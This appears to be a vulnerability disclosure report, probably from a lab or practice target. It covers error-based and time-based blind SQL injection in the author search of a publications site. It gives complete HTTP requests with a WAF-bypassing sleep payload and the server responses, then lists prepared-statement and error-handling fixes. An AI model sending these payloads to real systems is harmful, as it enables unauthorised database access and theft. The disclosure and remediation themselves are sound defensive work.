## Title
DoD Research Publications Management System - Error-Based and Time-Based Blind SQL Injection in Author Search (`authors` Multipart POST Parameter)

## Description
**Affected URL:** https://knowledge.pwnedbox.site/index.php

A SQL Injection vulnerability exists in the `authors` form-data parameter of the **Search Publications** endpoint (`POST /index.php`) on `knowledge.pwnedbox.site`. When a user searches for publications by year and author using a `multipart/form-data` request, the application interpolates the `authors` parameter directly into a MariaDB/MySQL `SELECT` query inside `/opt/lampp/htdocs/subdomains/knowledge/index.php` (line `62`) without parameterization or escaping. Submitting a single quote (`fdjtrk'`) triggers an uncaught `mysqli_sql_exception` syntax error revealing the full filesystem path and query structure, and injecting a WAF-bypassing subquery timing payload (`fdjtrk1'XOR(select(1)from(select(sleep(10)))a)XOR'Z`) confirms arbitrary SQL execution by delaying the server response by `10,205` milliseconds (`~10.2` seconds) and returning unauthorized publication records (`"id":"1"`, `"years":"2017"`).

## Steps to Reproduce
1. Navigate to `https://knowledge.pwnedbox.site/`, select a year (`2016`), enter `fdjtrk'` into the **AUTHOR(S)** search input, click **Search**, and intercept the `POST /index.php` `multipart/form-data` request in Burp Suite.
2. Observe the uncaught `mysqli_sql_exception` SQL syntax error in the HTTP response body, exposing `/opt/lampp/htdocs/subdomains/knowledge/index.php` on line `62` (`SELECT id, year...`).
3. Send the captured `POST /index.php` request to Burp Repeater and replace the `authors` multipart field value with a time-based blind SQL injection payload: `fdjtrk1'XOR(select(1)from(select(sleep(10)))a)XOR'Z`.
4. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,205 millis` (`~10.2` seconds) to return alongside `HTTP/2 200 OK` JSON data (`"success":true`, `"count":1`), confirming arbitrary SQL execution on the database backend.

## POC (Proof of Concept)
**Target Endpoint:** `https://knowledge.pwnedbox.site/index.php`

**Error-Based Multipart HTTP Request:**
```http
POST /index.php HTTP/2
Host: knowledge.pwnedbox.site
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryvzk0S2VBa0CJCSr0
Content-Length: 241

------WebKitFormBoundaryvzk0S2VBa0CJCSr0
Content-Disposition: form-data; name="years"

2016
------WebKitFormBoundaryvzk0S2VBa0CJCSr0
Content-Disposition: form-data; name="authors"

fdjtrk'
------WebKitFormBoundaryvzk0S2VBa0CJCSr0--
```

**Error Response Snippet:**
```html
<br />
<b>Fatal error</b>:  Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near ''fdjtrk''' at line 3 in <b>/opt/lampp/htdocs/subdomains/knowledge/index.php</b> on line <b>62</b><br />
```

**Time-Based Blind SQLi Multipart HTTP Request:**
```http
POST /index.php HTTP/2
Host: knowledge.pwnedbox.site
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryvzk0S2VBa0CJCSr0
Content-Length: 285

------WebKitFormBoundaryvzk0S2VBa0CJCSr0
Content-Disposition: form-data; name="years"

2016
------WebKitFormBoundaryvzk0S2VBa0CJCSr0
Content-Disposition: form-data; name="authors"

fdjtrk1'XOR(select(1)from(select(sleep(10)))a)XOR'Z
------WebKitFormBoundaryvzk0S2VBa0CJCSr0--
```

**JSON Response & Timing Confirmation:**
```json
{
    "success": true,
    "count": 1,
    "papers": [
        {
            "id": "1",
            "years": "2017",
            "title": "Advances in Secure Network Protocol Design for Military Infrastructure",
            "authors": "Hurlburt",
            "department": "Computer Science & Cybersecurity"
        }
    ]
}
```
*(Total response time: `10,205` milliseconds)*

**Visual Evidence:**
- DoD Research Publications Management System (`knowledge.pwnedbox.site`) submitting `fdjtrk'` in **AUTHOR(S)** and triggering a `mysqli_sql_exception` stack trace in Burp Proxy.
  <img width="1822" height="935" alt="image" src="https://github.com/user-attachments/assets/e6762880-5c09-42f7-90fa-39924014da77" /><br><br>

- Burp Suite Repeater executing `POST /index.php` with `fdjtrk1'XOR(select(1)from(select(sleep(10)))a)XOR'Z` in the `authors` multipart field, bypassing the active WAF, delaying the response by `10,205 millis`, and returning `2017` publication records despite filtering for `2016`.
  <img width="1913" height="887" alt="image" src="https://github.com/user-attachments/assets/f6a3f7bc-bf28-4489-b320-ed94d6981cb8" /><br>

## Impact
Because untrusted user input in the `authors` multipart parameter (and potentially `years`) is concatenated directly into backend SQL queries:
- **Unauthorized Database Exfiltration:** Attackers can bypass search filters and extract all data from the backend MySQL/MariaDB database—including restricted research publications, user credentials, internal groups, and administrative tables—using error-based or time-based blind SQL injection.
- **Database & Server Compromise:** Depending on database user privileges, attackers can modify or delete publication records or leverage file-write primitives (`INTO OUTFILE`) against `/opt/lampp/htdocs/`.


## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/knowledge/index.php` (line `62`) to use `mysqli_prepare()` or PDO prepared statements with bound parameters (`mysqli_stmt_bind_param($stmt, "ss", $years,$authors)`) rather than interpolating `$_POST['authors']` and `$_POST['years']` directly into the SQL query string.
2. **Validate Input Types & Formats:** Cast `years` strictly to an integer (`FILTER_VALIDATE_INT`) and validate `authors` against expected character allowlists before querying the database.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and catch `mysqli_sql_exception` exceptions gracefully so internal server paths, line numbers, and SQL query fragments are never returned in API responses.
